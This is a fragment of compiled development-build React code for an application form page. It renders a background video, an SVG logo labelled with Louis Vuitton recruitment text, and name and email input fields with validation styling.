                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("video", {
                        autoPlay: true,
                        muted: true,
                        loop: true,
                        playsInline: true,
                        className: "jsx-a7b4711c56bf31f7" + " " + "absolute inset-0 w-full h-full object-cover",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("source", {
                            src: "/Video/video1.mp4",
                            type: "video/mp4",
                            className: "jsx-a7b4711c56bf31f7"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                            lineNumber: 174,
                            columnNumber: 11
                        }, ("TURBOPACK compile-time value", void 0))
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                        lineNumber: 167,
                        columnNumber: 9
                    }, ("TURBOPACK compile-time value", void 0)),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "jsx-a7b4711c56bf31f7" + " " + "absolute inset-0 bg-black/40"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                        lineNumber: 178,
                        columnNumber: 9
                    }, ("TURBOPACK compile-time value", void 0)),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "jsx-a7b4711c56bf31f7" + " " + "relative z-10 w-full max-w-full sm:max-w-xl md:max-w-2xl mx-auto lg:px-4 max-lg:px-0",
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                className: "jsx-a7b4711c56bf31f7" + " " + "flex flex-col items-center justify-center text-center mb-4 sm:mb-6 md:mb-8 mt-16 sm:mt-0",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                        className: "jsx-a7b4711c56bf31f7" + " " + "items-center justify-center mx-auto mb-3 sm:mb-4",
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                            role: "img",
                                            viewBox: "0 0 283.46 60.66",
                                            version: "1.1",
                                            focusable: "false",
                                            xmlns: "http://www.w3.org/2000/svg",
                                            xmlnsXlink: "http://www.w3.org/1999/xlink",
                                            "aria-label": "Find your next job and build your career at Louis Vuitton by applying on our recruitment website",
                                            "aria-hidden": "true",
                                            className: "jsx-a7b4711c56bf31f7" + " " + "w-32 md:w-[8.25rem] h-[2.5rem] ",
                                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                                stroke: "none",
                                                strokeWidth: "1",
                                                fill: "#ffffff",
                                                fillRule: "evenodd",
                                                className: "jsx-a7b4711c56bf31f7",
                                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                                    className: "jsx-a7b4711c56bf31f7",
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                                            className: "jsx-a7b4711c56bf31f7",
                                                            children: [
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "282.91 .55 279.29 .55 278.74 1.1 278.74 18.35 260.39 0 259.84 .55 259.84 28.35 260.39 28.9 264.02 28.9 264.57 28.35 264.57 10.87 282.6 28.9 283.46 28.9 283.46 1.1 282.91 .55",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 187,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "192.13 1.1 192.13 5.28 196.85 5.28 196.85 28.9 201.57 28.9 201.57 5.28 205.75 5.28 206.3 4.72 206.3 .55 192.68 .55 192.13 1.1",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 188,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "209.45 1.1 209.45 5.28 214.17 5.28 214.17 28.9 218.9 28.9 218.9 5.28 223.07 5.28 223.62 4.72 223.62 .55 210 .55 209.45 1.1",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 189,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "4.72 .55 .55 .55 0 1.1 0 28.9 14.17 28.9 14.17 24.17 4.72 24.17 4.72 .55",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 190,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    d: "M31.5,.55c-7.83,0-14.17,6.35-14.17,14.17s6.35,14.17,14.17,14.17,14.17-6.35,14.17-14.17S39.32,.55,31.5,.55Zm0,23.62c-5.22,0-9.45-4.23-9.45-9.45s4.23-9.45,9.45-9.45,9.45,4.23,9.45,9.45-4.23,9.45-9.45,9.45Z",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 191,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    d: "M240.94,.55c-7.83,0-14.17,6.35-14.17,14.17s6.35,14.17,14.17,14.17,14.17-6.35,14.17-14.17-6.35-14.17-14.17-14.17Zm0,23.62c-5.22,0-9.45-4.23-9.45-9.45s4.23-9.45,9.45-9.45,9.45,4.23,9.45,9.45-4.23,9.45-9.45,9.45Z",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 192,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    d: "M66.69,.55l-.55,.55V19.45c0,2.61-2.12,4.72-4.72,4.72s-4.72-2.12-4.72-4.72V1.1l-.55-.55h-3.62l-.55,.55V19.45c0,5.22,4.23,9.45,9.45,9.45s9.45-4.23,9.45-9.45V1.1l-.55-.55h-3.62Z",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 193,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "80.31 1.1 80.31 28.9 84.49 28.9 85.04 28.35 85.04 .55 80.87 .55 80.31 1.1",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 194,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    d: "M165.91,.55l-.55,.55V19.45c0,2.61-2.12,4.72-4.72,4.72s-4.72-2.12-4.72-4.72V1.1l-.55-.55h-3.62l-.55,.55V19.45c0,5.22,4.23,9.45,9.45,9.45s9.45-4.23,9.45-9.45V1.1l-.55-.55h-3.62Z",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 195,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "179.53 1.1 179.53 28.9 183.7 28.9 184.25 28.35 184.25 .55 180.08 .55 179.53 1.1",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 196,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    d: "M102.76,12.56c-1.54-.85-2.01-1.15-3.15-1.89-1.06-.68-1.64-1.48-1.57-2.76,.09-1.7,1.61-3.03,3.23-3.03,1.36,0,2.62,.75,3.19,1.97h.87l2.76-2.76c-1.44-2.1-4.05-3.54-6.81-3.54s-4.41,.9-5.67,2.05c-1.63,1.49-2.64,3.62-2.64,5.83,0,2.96,1.66,5.43,3.23,6.34,1.53,.89,5.04,2.83,5.04,2.83,1.94,.93,2.25,2.73,2.01,3.94-.31,1.53-1.87,3.07-4.21,2.76-1.15-.16-2.36-1.02-2.91-1.46l-1.22-1.02-3.54,3.62c1.63,1.92,3.14,2.86,5.63,3.46,.88,.2,2.06,.28,2.72,.28,5.08,0,9.02-4.38,9.02-9.09s-4.26-6.59-5.94-7.52Z",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 197,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                                    points: "134.17 17.83 127.01 .55 121.89 .55 133.62 28.9 134.17 29.45 134.72 28.9 146.46 .55 141.34 .55 134.17 17.83",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 198,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                            lineNumber: 186,
                                                            columnNumber: 21
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                                            className: "jsx-a7b4711c56bf31f7",
                                                            children: [
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    d: "M122.59,55.96c0,1.86-.36,2.99-1.19,3.77-.65,.58-1.57,.93-2.52,.93-1.21,0-2.22-.4-3.15-1.27l1.57-1.92c.34,.5,.79,.77,1.31,.77s.99-.3,1.17-.81c.14-.38,.18-.77,.18-1.9v-8.66h2.62v9.08Z",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 201,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    d: "M141.42,53.62c0,3.97-3.17,7.02-7.26,7.02s-7.12-3.09-7.12-7.12,3.23-6.94,7.22-6.94,7.16,3.09,7.16,7.04Zm-11.68-.06c0,2.6,2,4.68,4.5,4.68s4.48-2.08,4.48-4.64-2-4.62-4.5-4.62-4.48,2.08-4.48,4.58Z",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 202,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    d: "M145.86,46.88h3.33c1.55,0,2.6,.26,3.29,.81,.75,.58,1.21,1.63,1.21,2.74,0,.73-.2,1.43-.5,1.92-.22,.3-.44,.48-.97,.81,.91,.2,1.33,.4,1.76,.85,.6,.6,.97,1.55,.97,2.54,0,1.07-.42,2.08-1.19,2.76-.79,.71-1.86,1.03-3.35,1.03h-4.54v-13.46Zm3.37,5.61c1.35,0,2.04-.58,2.04-1.76s-.69-1.73-2-1.73h-.79v3.49h.75Zm.38,5.73c1.78,0,2.62-.61,2.62-1.86,0-.65-.28-1.19-.79-1.49-.46-.3-.89-.38-1.98-.38h-.99v3.73h1.13Z",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 203,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    d: "M165.9,49.95c-.71-.79-1.33-1.09-2.18-1.09-1.07,0-1.9,.67-1.9,1.49,0,.73,.46,1.11,2.04,1.69,1.47,.54,2.08,.83,2.68,1.35,.79,.67,1.19,1.63,1.19,2.82,0,2.64-1.9,4.44-4.68,4.44-1.96,0-3.41-.81-4.62-2.56l1.69-1.63c.61,1.15,1.61,1.8,2.82,1.8s2.08-.79,2.08-1.9c0-.54-.24-1.01-.73-1.35-.26-.18-.79-.4-1.88-.81-2.42-.89-3.31-1.86-3.31-3.63,0-2.26,1.78-3.91,4.2-3.91,1.47,0,2.82,.5,3.95,1.49l-1.37,1.8Z",
                                                                    className: "jsx-a7b4711c56bf31f7" + " " + "cls-1"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                                    lineNumber: 204,
                                                                    columnNumber: 23
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                            lineNumber: 200,
                                                            columnNumber: 21
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                    lineNumber: 185,
                                                    columnNumber: 19
                                                }, ("TURBOPACK compile-time value", void 0))
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                lineNumber: 184,
                                                columnNumber: 17
                                            }, ("TURBOPACK compile-time value", void 0))
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                            lineNumber: 183,
                                            columnNumber: 15
                                        }, ("TURBOPACK compile-time value", void 0))
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                        lineNumber: 182,
                                        columnNumber: 13
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("h2", {
                                        className: "jsx-a7b4711c56bf31f7" + " " + "text-2xl sm:text-3xl md:text-4xl lg:text-5xl font-bold mb-3 sm:mb-4 uppercase tracking-wide text-white font-[lvr]",
                                        children: "Complete Your Application"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                        lineNumber: 211,
                                        columnNumber: 13
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("p", {
                                        className: "jsx-a7b4711c56bf31f7" + " " + "text-gray-400 text-sm sm:text-base font-[lvr]",
                                        children: "Please fill in your details to complete your application"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                        lineNumber: 215,
                                        columnNumber: 13
                                    }, ("TURBOPACK compile-time value", void 0))
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                lineNumber: 181,
                                columnNumber: 11
                            }, ("TURBOPACK compile-time value", void 0)),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("form", {
                                onSubmit: handleSubmit,
                                className: "jsx-a7b4711c56bf31f7" + " " + "bg-white/10 backdrop-blur-[15px] border border-white/30 rounded-xl sm:rounded-2xl p-4 sm:p-6 md:p-8",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                        className: "jsx-a7b4711c56bf31f7" + " " + "grid grid-cols-1 md:grid-cols-2 gap-3 sm:gap-4 mb-3 sm:mb-4",
                                        children: [
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                className: "jsx-a7b4711c56bf31f7",
                                                children: [
                                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("label", {
                                                        htmlFor: "firstName",
                                                        className: "jsx-a7b4711c56bf31f7" + " " + "block text-white text-xs sm:text-sm font-semibold mb-1.5 sm:mb-2 font-[lvr]",
                                                        children: "First Name *"
                                                    }, void 0, false, {
                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                        lineNumber: 223,
                                                        columnNumber: 17
                                                    }, ("TURBOPACK compile-time value", void 0)),
                                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("input", {
                                                        type: "text",
                                                        id: "firstName",
                                                        name: "firstName",
                                                        value: formData.firstName,
                                                        onChange: handleInputChange,
                                                        placeholder: "John",
                                                        className: "jsx-a7b4711c56bf31f7" + " " + `w-full py-2.5 sm:py-3 font-[lvr] px-3 sm:px-4 rounded-lg border-2 ${errors.firstName ? 'border-red-500' : 'border-white/50'} bg-white/20 backdrop-blur-[15px] text-white text-sm placeholder-white/60 focus:border-white focus:outline-none transition-all duration-200`
                                                    }, void 0, false, {
                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                        lineNumber: 226,
                                                        columnNumber: 17
                                                    }, ("TURBOPACK compile-time value", void 0)),
                                                    errors.firstName && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("p", {
                                                        className: "jsx-a7b4711c56bf31f7" + " " + "text-red-500 text-xs mt-1",
                                                        children: errors.firstName
                                                    }, void 0, false, {
                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                        lineNumber: 235,
                                                        columnNumber: 38
                                                    }, ("TURBOPACK compile-time value", void 0))
                                                ]
                                            }, void 0, true, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                lineNumber: 222,
                                                columnNumber: 15
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                className: "jsx-a7b4711c56bf31f7",
                                                children: [
                                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("label", {
                                                        htmlFor: "lastName",
                                                        className: "jsx-a7b4711c56bf31f7" + " " + "block text-white text-xs sm:text-sm font-semibold mb-1.5 sm:mb-2 font-[lvr]",
                                                        children: "Last Name *"
                                                    }, void 0, false, {
                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                        lineNumber: 239,
                                                        columnNumber: 17
                                                    }, ("TURBOPACK compile-time value", void 0)),
                                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("input", {
                                                        type: "text",
                                                        id: "lastName",
                                                        name: "lastName",
                                                        value: formData.lastName,
                                                        onChange: handleInputChange,
                                                        placeholder: "Doe",
                                                        className: "jsx-a7b4711c56bf31f7" + " " + `w-full py-2.5 sm:py-3 px-3 sm:px-4 rounded-lg font-[lvr] border-2 ${errors.lastName ? 'border-red-500' : 'border-white/50'} bg-white/20 backdrop-blur-[15px] text-white text-sm placeholder-white/60 focus:border-white focus:outline-none transition-all duration-200`
                                                    }, void 0, false, {
                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                        lineNumber: 242,
                                                        columnNumber: 17
                                                    }, ("TURBOPACK compile-time value", void 0)),
                                                    errors.lastName && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("p", {
                                                        className: "jsx-a7b4711c56bf31f7" + " " + "text-red-500 text-xs mt-1",
                                                        children: errors.lastName
                                                    }, void 0, false, {
                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                        lineNumber: 251,
                                                        columnNumber: 37
                                                    }, ("TURBOPACK compile-time value", void 0))
                                                ]
                                            }, void 0, true, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                lineNumber: 238,
                                                columnNumber: 15
                                            }, ("TURBOPACK compile-time value", void 0))
                                        ]
                                    }, void 0, true, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                        lineNumber: 221,
                                        columnNumber: 13
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                        className: "jsx-a7b4711c56bf31f7" + " " + "mb-3 sm:mb-4",
                                        children: [
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("label", {
                                                htmlFor: "email",
                                                className: "jsx-a7b4711c56bf31f7" + " " + "block text-white text-xs sm:text-sm font-semibold mb-1.5 sm:mb-2 font-[lvr]",
                                                children: "Email Address *"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/ApplicationComplete.js",
                                                lineNumber: 256,
                                                columnNumber: 15
                                            }, ("TURBOPACK compile-time value", void 0)),
